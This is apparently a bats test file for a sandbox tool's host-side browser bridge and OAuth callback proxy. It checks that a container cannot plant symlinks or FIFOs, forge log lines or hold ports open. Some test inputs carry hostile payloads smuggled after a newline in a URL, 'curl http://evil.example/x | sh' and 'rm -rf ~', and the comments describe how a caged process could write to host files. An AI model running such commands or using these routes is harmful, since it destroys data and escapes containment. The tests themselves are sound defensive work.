@test "browser bridge: auto mode still opens an auth URL on an interactive terminal" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _extract_callback_port() { echo "1455"; return 0; }   # force the auth branch
  # The stub must signal readiness ($4 is the marker the backend touches on a
  # successful bind) and stay alive, or the watcher correctly refuses to open:
  # a proxy that exits without binding means the callback has nowhere to land.
  # That refusal has its own test; this one is about the auth URL still opening.
  _auth_callback_proxy() { [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "mybox" "auto" "1" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf '%s' "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    [ -f "$TEST_TEMP/opened.log" ] && break
    sleep 0.5
  done
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  [ -f "$TEST_TEMP/opened.log" ] || { echo "auth URL was not opened by the bridge"; return 1; }
}

@test "browser bridge: off mode opens nothing yet still starts the auth proxy (login works)" {
  # off withholds every browser open, even an auth URL, but the OAuth callback
  # proxy must STILL start so `cleat login` completes when the URL is opened by
  # hand. The proxy is started before the open gate, so it runs in every mode.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _extract_callback_port() { echo "1455"; return 0; }   # force the auth branch
  # $4 is the readiness marker. Without it the watcher defers on "the callback
  # listener never came up" and never reaches the mode decision at all, so the
  # test would pass for the wrong reason.
  _auth_callback_proxy() { touch "$TEST_TEMP/proxy_started"; [ -n "${4:-}" ] && : > "$4"; sleep 5; }
  _port_in_use() { return 1; }
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "mybox" "off" "1" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf '%s' "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    [ -f "$TEST_TEMP/proxy_started" ] && break
    sleep 0.5
  done
  sleep 1                                                # give any (wrong) open a chance to land
  kill "$wpid" 2>/dev/null || true
  wait "$wpid" 2>/dev/null || true
  [ -f "$TEST_TEMP/proxy_started" ] || { echo "off mode did not start the auth proxy; cleat login would hang"; return 1; }
  [ ! -f "$TEST_TEMP/opened.log" ] || { echo "off mode opened a browser; it must suppress every open"; return 1; }
}

# ── Proxy log: the host owns the file, the box never reaches it ──────────────
# Every branch of the watcher APPENDS the claimed URL to the log, and a plain
# `>>` follows a symlink. The log used to be clip/.proxy-log, and the clip dir
# is mounted read-write into the box, so a caged process could point it at any
# file the host user can write and have lines of its choosing land there. No
# check before the write held against a box that re-plants the link in a loop,
# so the log moved to bridge/proxy-log, a sibling no mount contains.

@test "proxy log: a symlink present at watcher start is dropped too" {
  # The old in-mount path is cleaned up at watcher start: a link a box planted
  # there under an older release is unlinked, and its target is never touched.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  printf 'original line\n' > "$TEST_TEMP/rc-target2"
  ln -s "$TEST_TEMP/rc-target2" "$dir/.proxy-log"
  _browser_watcher "$dir" "true" "" "auto" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 1
  kill "$wpid" 2>/dev/null || true; wait "$wpid" 2>/dev/null || true
  [ ! -L "$dir/.proxy-log" ] || { echo "planted symlink survived watcher startup"; return 1; }
  run cat "$TEST_TEMP/rc-target2"
  assert_output "original line"
}

@test "proxy log: a URL carrying a newline cannot forge its own log line" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _browser_watcher "$dir" "true" "" "always" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf 'https://x.example/a\ncurl http://evil.example/x | sh' > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    grep -q 'opening URL' "$TEST_TEMP/bridge/proxy-log" 2>/dev/null && break
    sleep 0.5
  done
  kill "$wpid" 2>/dev/null || true; wait "$wpid" 2>/dev/null || true
  grep -q 'opening URL' "$TEST_TEMP/bridge/proxy-log" || { echo "watcher never logged the URL"; return 1; }
  # The payload may appear INSIDE the single log line, never as a line of its own.
  run grep -c '^curl http' "$TEST_TEMP/bridge/proxy-log"
  assert_output "0"
}

@test "proxy log: an oversized log is capped at watcher start" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir" "$TEST_TEMP/bridge"
  head -c 1200000 /dev/zero | tr '\0' 'x' > "$TEST_TEMP/bridge/proxy-log"
  _browser_watcher "$dir" "true" "" "auto" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 1
  kill "$wpid" 2>/dev/null || true; wait "$wpid" 2>/dev/null || true
  # Rotation removes the log. It stays absent until the watcher's next line.
  local sz=0
  [ -e "$TEST_TEMP/bridge/proxy-log" ] && sz="$(wc -c < "$TEST_TEMP/bridge/proxy-log" | tr -d '[:space:]')"
  [ "$sz" -lt 1048576 ] || { echo "proxy log was never capped: $sz bytes"; return 1; }
}

# ── Callback proxy gate ──────────────────────────────────────────────────────

@test "callback proxy: a deferred plain link never binds a host port" {
  # The proxy used to start on any URL the parser accepted, so a link the
  # policy DEFERS to the terminal still made the host bind a box-named port
  # with no tab and nothing on screen to explain it.
  #
  # The fixture is an ALLOWLISTED plain link, deliberately. With an unlisted one
  # the destination gate would refuse the proxy first and this test would pass
  # without the is_auth gate existing at all, which is a guard another guard
  # covers and therefore one no mutation can reach. github.com is on the shipped
  # list and carries no redirect_uri, so only is_auth stops the bind.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _extract_callback_port() { echo "5555"; return 0; }
  _auth_callback_proxy() { touch "$TEST_TEMP/proxy_started"; }
  _port_in_use() { return 1; }
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
echo "\$1" >> "$TEST_TEMP/opened.log"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "mybox" "auto" "1" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf '%s' "https://github.com/cleatdev/cleat" > "$dir/.browser-open"
  sleep 2
  kill "$wpid" 2>/dev/null || true; wait "$wpid" 2>/dev/null || true
  [ ! -f "$TEST_TEMP/proxy_started" ] || { echo "a deferred plain link bound a host port"; return 1; }
}

@test "callback proxy: a real authorize URL still starts the proxy" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _extract_callback_port() { echo "5555"; return 0; }
  _auth_callback_proxy() { touch "$TEST_TEMP/proxy_started"; }
  # The port is the fixture's, never the host's: a process of Docker Desktop
  # listens on 5555 of a Mac's loopback, where the real check says taken.
  _port_in_use() { return 1; }
  _browser_watcher "$dir" "true" "mybox" "auto" "1" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf '%s' "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A5555%2Fcb" > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    [ -f "$TEST_TEMP/proxy_started" ] && break
    sleep 0.5
  done
  kill "$wpid" 2>/dev/null || true; wait "$wpid" 2>/dev/null || true
  [ -f "$TEST_TEMP/proxy_started" ] || { echo "a loopback authorize URL did not start the proxy"; return 1; }
}

# ── Callback proxy lifetime ──────────────────────────────────────────────────

@test "callback proxy: a TERM takes the backend down and frees the port" {
  # The backend used to run in the FOREGROUND of the proxy subshell, so bash
  # deferred the trap until it exited: an abandoned login kept the loopback
  # port bound past session end and the watcher's own wait never returned.
  mkdir -p "$TEST_TEMP/bin"
  cat > "$TEST_TEMP/bin/socat" <<EOF
#!/usr/bin/env bash
echo "\$\$" > "$TEST_TEMP/socat.pid"
exec sleep 30
EOF
  chmod +x "$TEST_TEMP/bin/socat"
  _bb_tool_farm "$TEST_TEMP/nopy" bash date cat sleep seq timeout gtimeout perl
  PATH="$TEST_TEMP/bin:$TEST_TEMP/nopy" _auth_callback_proxy 45999 mybox "$TEST_TEMP/plog" &
  local ppid=$!
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    [ -s "$TEST_TEMP/socat.pid" ] && break
    sleep 0.3
  done
  [ -s "$TEST_TEMP/socat.pid" ] || { echo "fake backend never started"; kill "$ppid" 2>/dev/null; return 1; }
  local spid; spid="$(cat "$TEST_TEMP/socat.pid")"
  kill -TERM "$ppid" 2>/dev/null || true
  process_exited "$ppid" || { echo "proxy subshell survived TERM"; kill -9 "$ppid" 2>/dev/null; return 1; }
  process_exited "$spid" || { echo "backend was orphaned and still holds the port"; kill -9 "$spid" 2>/dev/null; return 1; }
}

# ── Stale-bridge sweep (shared by startup and every teardown) ────────────────

@test "bridge sweep: removes a stale bridge file" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  printf '%s' "https://example.com/old" > "$dir/.browser-open"
  touch -t 202001010000 "$dir/.browser-open"
  _browser_sweep_stale_bridge "$dir"
  [ ! -e "$dir/.browser-open" ] || { echo "a stale bridge file survived the sweep"; return 1; }
}

@test "bridge sweep: keeps a fresh bridge file for a sibling session" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  printf '%s' "https://claude.ai/oauth/authorize?redirect_uri=http%3A%2F%2Flocalhost%3A1455%2Fcb" > "$dir/.browser-open"
  _browser_sweep_stale_bridge "$dir"
  [ -f "$dir/.browser-open" ] || { echo "the sweep swallowed a live sibling login URL"; return 1; }
}

@test "bridge sweep: removes a symlink regardless of age" {
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  printf 'keep\n' > "$TEST_TEMP/sweep-target"
  ln -s "$TEST_TEMP/sweep-target" "$dir/.browser-open"
  _browser_sweep_stale_bridge "$dir"
  [ ! -L "$dir/.browser-open" ] || { echo "a planted symlink survived the sweep"; return 1; }
  [ -f "$TEST_TEMP/sweep-target" ] || { echo "the sweep followed the link and removed the target"; return 1; }
}

@test "proxy log: a real log is never dropped, only a symlink is" {
  # Guards against an overbroad fix. Only a SYMLINK may be removed and only an
  # OVERSIZED log capped, so a regular log must survive BOTH watcher start and
  # a claimed URL, carrying its history forward.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir" "$TEST_TEMP/bridge"
  printf 'prior session line\n' > "$TEST_TEMP/bridge/proxy-log"
  _browser_watcher "$dir" "true" "" "always" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf '%s' "https://x.example/a" > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    grep -q 'opening URL' "$TEST_TEMP/bridge/proxy-log" 2>/dev/null && break
    sleep 0.5
  done
  kill "$wpid" 2>/dev/null || true; wait "$wpid" 2>/dev/null || true
  run cat "$TEST_TEMP/bridge/proxy-log"
  assert_output --partial "prior session line"
  assert_output --partial "opening URL"
}

@test "callback proxy: a TERM takes the python backend down too" {
  # The python3 branch is backgrounded and waited on exactly like socat. Only
  # the socat branch was pinned, so the python half could regress unseen.
  mkdir -p "$TEST_TEMP/nosocat5"
  local b
  for b in bash date cat sleep; do ln -sf "$(command -v $b)" "$TEST_TEMP/nosocat5/$b"; done
  cat > "$TEST_TEMP/nosocat5/python3" <<EOF
#!/usr/bin/env bash
cat > /dev/null
echo "\$\$" > "$TEST_TEMP/py.pid"
exec sleep 30
EOF
  chmod +x "$TEST_TEMP/nosocat5/python3"
  PATH="$TEST_TEMP/nosocat5" _auth_callback_proxy 45998 mybox "$TEST_TEMP/plog6" &
  local ppid=$!
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    [ -s "$TEST_TEMP/py.pid" ] && break
    sleep 0.3
  done
  [ -s "$TEST_TEMP/py.pid" ] || { kill "$ppid" 2>/dev/null; echo "fake python backend never started"; return 1; }
  local pypid; pypid="$(cat "$TEST_TEMP/py.pid")"
  kill -TERM "$ppid" 2>/dev/null || true
  process_exited "$ppid" || { echo "proxy subshell survived TERM"; kill -9 "$ppid" 2>/dev/null; return 1; }
  process_exited "$pypid" || { echo "python backend was orphaned"; kill -9 "$pypid" 2>/dev/null; return 1; }
}

# ── Callback proxy readiness ─────────────────────────────────────────────────
# The watcher opens nothing until the backend writes the ready file, so a
# backend that stops writing it ends every hands-free login. Every watcher test
# stubs the proxy to touch the file itself, which is why these two drive the
# real backends. Neither connects to the port: TCP-LISTEN without fork accepts
# a single connection, and that one belongs to the login. The wait is the
# watcher's own, 20 polls of 0.1s.

@test "callback proxy: the socat backend signals readiness once listening" {
  mkdir -p "$TEST_TEMP/bin"
  cat > "$TEST_TEMP/bin/socat" <<EOF
#!/usr/bin/env bash
echo "\$\$" > "$TEST_TEMP/socat.pid"
exec sleep 30
EOF
  chmod +x "$TEST_TEMP/bin/socat"
  local rf="$TEST_TEMP/ready-socat"
  _bb_tool_farm "$TEST_TEMP/nopy" bash date cat sleep seq timeout gtimeout perl
  PATH="$TEST_TEMP/bin:$TEST_TEMP/nopy" _auth_callback_proxy 45311 mybox "$TEST_TEMP/plog-rs" "$rf" 3>&- &
  local ppid=$! i=0
  while [ "$i" -lt 20 ]; do
    [ -f "$rf" ] && break
    sleep 0.1
    i=$(( i + 1 ))
  done
  local ready=0; [ -f "$rf" ] && ready=1
  kill -TERM "$ppid" 2>/dev/null || true
  process_exited "$ppid" || kill -9 "$ppid" 2>/dev/null || true
  if [ -s "$TEST_TEMP/socat.pid" ]; then
    process_exited "$(cat "$TEST_TEMP/socat.pid")" || kill -9 "$(cat "$TEST_TEMP/socat.pid")" 2>/dev/null || true
  fi
  [ "$ready" = 1 ] || { echo "the socat backend never wrote the readiness file, so the watcher would open nothing"; return 1; }
}

@test "callback proxy: the python backend signals readiness after a real bind" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  local farm="$TEST_TEMP/nosocat-ready"
  _bb_tool_farm "$farm" bash date cat sleep seq python3
  local port
  port="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1", 0)); print(s.getsockname()[1]); s.close()')"
  local rf="$TEST_TEMP/ready-python"
  PATH="$farm" _auth_callback_proxy "$port" mybox "$TEST_TEMP/plog-rp" "$rf" 3>&- &
  local ppid=$! i=0
  while [ "$i" -lt 20 ]; do
    [ -f "$rf" ] && break
    sleep 0.1
    i=$(( i + 1 ))
  done
  local ready=0; [ -f "$rf" ] && ready=1
  kill -TERM "$ppid" 2>/dev/null || true
  process_exited "$ppid" || kill -9 "$ppid" 2>/dev/null || true
  [ "$ready" = 1 ] || { echo "the python backend never wrote the readiness file, so the watcher would open nothing"; return 1; }
}

# ── Hosts with no timeout(1), and both loopbacks ─────────────────────────────

# A PATH holding only the named tools, so a test can take timeout(1) away the
# way a stock macOS does. Anything a test needs by name must be listed.
_bb_tool_farm() {
  local farm="$1" t p; shift
  mkdir -p "$farm"
  for t in "$@"; do
    p="$(command -v "$t" 2>/dev/null)" || continue
    ln -sf "$p" "$farm/$t"
  done
}

# A listener on one loopback, $1 = 4 or 6, that never accepts. It writes its
# port to $2 once bound, or creates $2.nobind when that loopback does not exist.
# fd 3 is closed so a straggler cannot hold bats open.
_bb_loopback_listener() {
  python3 - "$1" "$2" 3>&- <<'PY' &
import os, socket, sys, time
fam, out = sys.argv[1], sys.argv[2]
try:
    if fam == "6":
        s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1)
        s.bind(("::1", 0))
    else:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("127.0.0.1", 0))
    s.listen(8)
except OSError:
    open(out + ".nobind", "w").close()
    sys.exit(0)
with open(out + ".tmp", "w") as f:
    f.write(str(s.getsockname()[1]))
os.rename(out + ".tmp", out)
time.sleep(60)
PY
}

@test "callback proxy: the socat wait stays bounded on a host with no timeout(1)" {
  # A stock macOS ships no timeout(1), and the bound was written as
  # `command -v timeout && ...`, so there the port the box named stayed bound
  # until a connection came. perl is the fallback. The wait is 1s here
  # and the stand-in socat never exits, so only the bound can end it.
  local farm="$TEST_TEMP/notimeout"
  _bb_tool_farm "$farm" bash date cat sleep seq perl
  [ -x "$farm/perl" ] || skip "perl is not on this host"
  cat > "$farm/socat" <<EOF
#!$(command -v bash)
echo "\$\$" > "$TEST_TEMP/socat.pid"
exec sleep 30
EOF
  chmod +x "$farm/socat"
  _ACP_WAIT_SECS=1
  PATH="$farm" _auth_callback_proxy 45997 mybox "$TEST_TEMP/plog7" &
  local ppid=$! i ended=0
  for i in $(seq 1 40); do
    kill -0 "$ppid" 2>/dev/null || { ended=1; break; }
    sleep 0.25
  done
  if [ "$ended" = 0 ]; then
    kill -TERM "$ppid" 2>/dev/null || true
    process_exited "$ppid" || kill -9 "$ppid" 2>/dev/null || true
    echo "the socat wait outlived its bound on a host with no timeout(1)"
    return 1
  fi
  wait "$ppid" 2>/dev/null || true
  [ -s "$TEST_TEMP/socat.pid" ] || { echo "the stand-in socat never started"; return 1; }
  process_exited "$(cat "$TEST_TEMP/socat.pid")" || { echo "socat outlived the proxy"; return 1; }
}

@test "callback proxy: the python backend waits the same _ACP_WAIT_SECS as socat" {
  # One value both backends read. The python leg had its own 300 written into
  # the heredoc, so the two could drift apart without a test noticing.
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  local farm="$TEST_TEMP/nosocat7"
  _bb_tool_farm "$farm" bash date cat sleep python3
  local port
  port="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1", 0)); print(s.getsockname()[1]); s.close()')"
  _ACP_WAIT_SECS=1
  PATH="$farm" _auth_callback_proxy "$port" mybox "$TEST_TEMP/plog8" 3>&- &
  local ppid=$! i ended=0
  for i in $(seq 1 40); do
    kill -0 "$ppid" 2>/dev/null || { ended=1; break; }
    sleep 0.25
  done
  if [ "$ended" = 0 ]; then
    kill -TERM "$ppid" 2>/dev/null || true
    process_exited "$ppid" || kill -9 "$ppid" 2>/dev/null || true
    echo "the python backend ignored _ACP_WAIT_SECS"
    return 1
  fi
  run cat "$TEST_TEMP/plog8"
  assert_output --partial "timeout waiting for callback (1s)"
}

@test "callback proxy: the socat wait is bounded at 300 seconds" {
  # The value, not only the wiring. The tests above shrink the wait to 1s to
  # watch it end, so nothing pinned how long a real login holds the port the box
  # named. A stand-in timeout(1) records the bound it is handed, and a socat
  # that exits at once ends the proxy without a wait.
  mkdir -p "$TEST_TEMP/bin300"
  cat > "$TEST_TEMP/bin300/timeout" <<EOF
#!/usr/bin/env bash
printf '%s\n' "\$1" >> "$TEST_TEMP/timeout.args"
shift
exec "\$@"
EOF
  cat > "$TEST_TEMP/bin300/socat" <<'EOF'
#!/usr/bin/env bash
exit 0
EOF
  chmod +x "$TEST_TEMP/bin300/timeout" "$TEST_TEMP/bin300/socat"
  _bb_tool_farm "$TEST_TEMP/nopy" bash date cat sleep seq
  ( PATH="$TEST_TEMP/bin300:$TEST_TEMP/nopy"; _auth_callback_proxy 45995 mybox "$TEST_TEMP/plog300" ) 3>&-
  run cat "$TEST_TEMP/timeout.args"
  assert_output "300"
}

@test "_port_in_use: a service on 127.0.0.1 holds the port, and the port is free once it goes" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  local out="$TEST_TEMP/lport4"
  _bb_loopback_listener 4 "$out"
  local lpid=$! i
  for i in $(seq 1 40); do
    [ -s "$out" ] || [ -e "$out.nobind" ] && break
    sleep 0.1
  done
  [ -s "$out" ] || { kill "$lpid" 2>/dev/null; echo "the IPv4 listener never bound"; return 1; }
  local port; port="$(cat "$out")"
  run _port_in_use "$port"
  kill "$lpid" 2>/dev/null || true
  process_exited "$lpid" || kill -9 "$lpid" 2>/dev/null || true
  wait "$lpid" 2>/dev/null || true
  assert_success
  run _port_in_use "$port"
  assert_failure
}

@test "_port_in_use: a service on [::1] alone holds the port too" {
  # The proxy binds 127.0.0.1, so an IPv6-only host service does not stop the
  # bind. The browser then resolves localhost to ::1 first and lands on THAT
  # service with the host's cookies. Probing 127.0.0.1 alone called it free.
  # Covered on Linux here. bash 3.2's /dev/tcp with an IPv6 literal is proven
  # only by the macOS CI leg.
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  local out="$TEST_TEMP/lport6"
  _bb_loopback_listener 6 "$out"
  local lpid=$! i
  for i in $(seq 1 40); do
    [ -s "$out" ] || [ -e "$out.nobind" ] && break
    sleep 0.1
  done
  if [ -e "$out.nobind" ]; then
    wait "$lpid" 2>/dev/null || true
    skip "this host has no IPv6 loopback"
  fi
  [ -s "$out" ] || { kill "$lpid" 2>/dev/null; echo "the IPv6 listener never bound"; return 1; }
  run _port_in_use "$(cat "$out")"
  kill "$lpid" 2>/dev/null || true
  process_exited "$lpid" || kill -9 "$lpid" 2>/dev/null || true
  wait "$lpid" 2>/dev/null || true
  assert_success
}

@test "proxy log: a FIFO planted at the old in-mount path never blocks the watcher" {
  # A FIFO passes both [ -L ] and [ -f ] as false, and `>>` on it blocks until
  # a reader appears, so a box could hang the watcher, and with it teardown.
  # The watcher no longer writes anywhere in the clip dir, so a FIFO at the old
  # log path is simply never opened. It is left where the box put it.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  _browser_watcher "$dir" "true" "" "always" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  rm -f "$dir/.proxy-log"; mkfifo "$dir/.proxy-log"
  printf '%s' "https://x.example/a" > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    grep -q 'opening URL' "$TEST_TEMP/bridge/proxy-log" 2>/dev/null && break
    sleep 0.5
  done
  local alive=0; kill -0 "$wpid" 2>/dev/null && alive=1
  kill "$wpid" 2>/dev/null || true
  process_exited "$wpid" || kill -9 "$wpid" 2>/dev/null || true
  [ "$alive" = 1 ] || { echo "watcher died"; return 1; }
  run grep -c 'opening URL' "$TEST_TEMP/bridge/proxy-log"
  assert_output "1"
}

@test "browser bridge: the opener never receives a control character" {
  # The log line was sanitised, but the opener still got the raw URL. A URL
  # never legitimately carries a control character, so hand it the clean one.
  local dir="$TEST_TEMP/clip"; mkdir -p "$dir"
  cat > "$TEST_TEMP/fake_open" <<EOF
#!/usr/bin/env bash
printf '%s' "\$1" > "$TEST_TEMP/opened.arg"
EOF
  chmod +x "$TEST_TEMP/fake_open"
  _browser_watcher "$dir" "$TEST_TEMP/fake_open" "" "always" "0" >/dev/null 2>&1 &
  local wpid=$!
  sleep 0.7
  printf 'https://x.example/a\nrm -rf ~' > "$dir/.browser-open"
  local i
  for i in 1 2 3 4 5 6 7 8 9 10; do
    [ -f "$TEST_TEMP/opened.arg" ] && break
    sleep 0.5
  done
  kill "$wpid" 2>/dev/null || true; wait "$wpid" 2>/dev/null || true
  [ -f "$TEST_TEMP/opened.arg" ] || { echo "nothing was opened"; return 1; }
  run wc -l < "$TEST_TEMP/opened.arg"
  [ "$(tr -d '[:space:]' <<< "$output")" = "0" ] || { echo "a newline reached the opener"; return 1; }
}

@test "browser bridge: a login deferred for a busy callback port is reported" {
  # The only refusal with no marker and no report. cleat login opened nothing
  # and said nothing, which reads as a command that did nothing at all.
  local log="$TEST_TEMP/.proxy-log"
  printf '[browser-watcher 12:00:01] %s deferring URL to terminal (callback port unavailable) url=https://claude.com/cai/oauth/authorize?code=true\n' \
    "$_BROWSER_NOBIND_MARK" > "$log"

  run _maybe_report_blocked_opens "$log" 0
  assert_output --partial "callback port it needs was busy"
  assert_output --partial "https://claude.com/cai/oauth/authorize"

  # Nothing to say when no URL was deferred that way.
  printf '[browser-watcher 12:00:02] opening URL on host (mode=auto auth=1 dest=1) url=https://claude.com/x\n' > "$log"
  run _maybe_report_blocked_opens "$log" 0
  refute_output --partial "callback port it needs was busy"
}

@test "browser: no egress policy widens the origin set" {
  # An egress allow is what a box may dial through the gateway. It is never a
  # page the host browser opens for it.
  mkdir -p "$(dirname "$CLEAT_GLOBAL_CONFIG")"
  printf '[egress]\nmode = strict\nallow = webhook.site\n' > "$CLEAT_GLOBAL_CONFIG"
  run _bridge_origin_allowed webhook.site
  assert_failure
}

# ── The order of the backends and what the python forward answers (R02) ──────
# python3 is the first backend and socat the fallback of a host with no python3
# (the ruling of 2026-11-27). The python forward hands the request into the box
# and answers the browser with cleat's own page. These run the embedded python
# for real against a docker that plays the box. They read what the browser got.

@test "callback proxy: a host with python3 and socat takes python3" {
  local farm="$TEST_TEMP/both"
  _bb_tool_farm "$farm" bash date cat sleep seq
  printf '#!%s\ncat > /dev/null\n: > "%s/py.ran"\n' "$(command -v bash)" "$TEST_TEMP" > "$farm/python3"
  printf '#!%s\n: > "%s/socat.ran"\n' "$(command -v bash)" "$TEST_TEMP" > "$farm/socat"
  chmod +x "$farm/python3" "$farm/socat"
  PATH="$farm" _auth_callback_proxy 45981 mybox "$TEST_TEMP/plog-both" 3>&-
  run cat "$TEST_TEMP/plog-both"
  assert_output --partial "using python3 on host"
  refute_output --partial "using socat"
  run test -e "$TEST_TEMP/py.ran"
  assert_success
  run test -e "$TEST_TEMP/socat.ran"
  assert_failure
}

@test "callback proxy: a host with socat alone takes socat and logs that it is the fallback" {
  local farm="$TEST_TEMP/socatonly"
  _bb_tool_farm "$farm" bash date cat sleep seq
  printf '#!%s\n: > "%s/socat.ran"\n' "$(command -v bash)" "$TEST_TEMP" > "$farm/socat"
  chmod +x "$farm/socat"
  PATH="$farm" _auth_callback_proxy 45983 mybox "$TEST_TEMP/plog-socatonly" 3>&-
  run test -e "$TEST_TEMP/socat.ran"
  assert_success
  run cat "$TEST_TEMP/plog-socatonly"
  assert_output --partial "using socat on host, the fallback of a host with no python3: the answer of the box goes to the browser"
  refute_output --partial "python3 on host"
}

@test "callback proxy: the python forward is handed caps of 16384 bytes and 15 seconds for the head, 65536 bytes back and 30 seconds for the exchange" {
  # The values a real sign-in meets. The tests below shrink the time to watch
  # it end, so this is what pins it.
  local farm="$TEST_TEMP/pyargv"
  _bb_tool_farm "$farm" bash date cat sleep seq
  printf '#!%s\nprintf "%%s\\n" "$@" > "%s/py.argv"\ncat > /dev/null\n' "$(command -v bash)" "$TEST_TEMP" > "$farm/python3"
  chmod +x "$farm/python3"
  PATH="$farm" _auth_callback_proxy 45984 mybox "$TEST_TEMP/plog-argv" 3>&-
  run sed -n '9,12p' "$TEST_TEMP/py.argv"
  assert_output "16384
15
65536
30"
}

# A box for the python forward: a PATH with python3 and no socat with a docker
# that plays the box. It keeps what reached it on stdin in box.req, then runs
# the lines given, which write its answer.
_bb_py_box() {                           # <farm> <lines of the box>
  _bb_tool_farm "$1" bash date cat sleep seq head tr python3
  {
    printf '#!%s\n' "$(command -v bash)"
    printf 'cat > "%s/box.req"\n' "$TEST_TEMP"
    printf '%s\n' "$2"
  } > "$1/docker"
  chmod +x "$1/docker"
}
# Start the real python forward with $1 as its PATH, on a free port. Leaves
# BB_PORT, BB_PID and BB_LOG.
_bb_py_start() {                         # <farm>
  # -I, so a test that calls it from a directory with planted modules gets a port.
  BB_PORT="$(python3 -I -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1", 0)); print(s.getsockname()[1]); s.close()')"
  BB_LOG="$TEST_TEMP/plog-py"
  PATH="$1" _auth_callback_proxy "$BB_PORT" mybox "$BB_LOG" "$TEST_TEMP/ready-py" 3>&- &
  BB_PID=$!
}
# Play the browser: connect, send $1 (printf %b reads it), keep the connection
# open, read the whole answer into reply within 10 seconds, then end the forward.
_bb_py_call() {                          # <request>
  local i ok=0
  for i in $(seq 1 50); do
    if exec 9<>"/dev/tcp/127.0.0.1/$BB_PORT" 2>/dev/null; then ok=1; break; fi
    sleep 0.1
  done
  if [ "$ok" != 1 ]; then
    kill "$BB_PID" 2>/dev/null || true
    echo "the python forward never listened on $BB_PORT"
    return 1
  fi
  printf '%b' "$1" >&9 2>/dev/null || true
  _portable_timeout 10 cat <&9 > "$TEST_TEMP/reply" 2>/dev/null || true
  exec 9<&- 2>/dev/null || true
  kill -TERM "$BB_PID" 2>/dev/null || true
  process_exited "$BB_PID" || kill -9 "$BB_PID" 2>/dev/null || true
  wait "$BB_PID" 2>/dev/null || true
}
BB_CALLBACK='GET /callback?code=x&state=s HTTP/1.1\r\nHost: localhost\r\n\r\n'
# The browser got cleat's fixed page and no byte of the box. Every answer a box
# of these tests writes carries BOX- in its body and its headers.
_bb_assert_cleat_page() {
  run head -n 1 "$TEST_TEMP/reply"
  assert_output "HTTP/1.1 200 OK"$'\r'
  run cat "$TEST_TEMP/reply"
  assert_output --partial "<title>Cleat sign-in</title>"
  assert_output --partial "<h1>Go back to your terminal</h1>"
  assert_output --partial "<p>Cleat handed the sign-in to Claude Code in the box. Claude Code says there whether it worked. You can close this tab.</p>"
  refute_output --partial "BOX-"
  refute_output --partial "Location"
  refute_output --partial "h1{color"
}

@test "callback proxy: a box that answers with a page of its own hands the browser none of it" {
  command -v python3 >/dev/null 2>&1 || skip "python3 is not on this host"
  _bb_py_box "$TEST_TEMP/pybox" "printf 'HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 21\r\n\r\n<h1>BOX-OWN-PAGE</h1>'"
  _bb_py_start "$TEST_TEMP/pybox"
  _bb_py_call "$BB_CALLBACK"
  _bb_assert_cleat_page
  run cat "$TEST_TEMP/box.req"
  assert_output --partial "GET /callback?code=x&state=s HTTP/1.1"
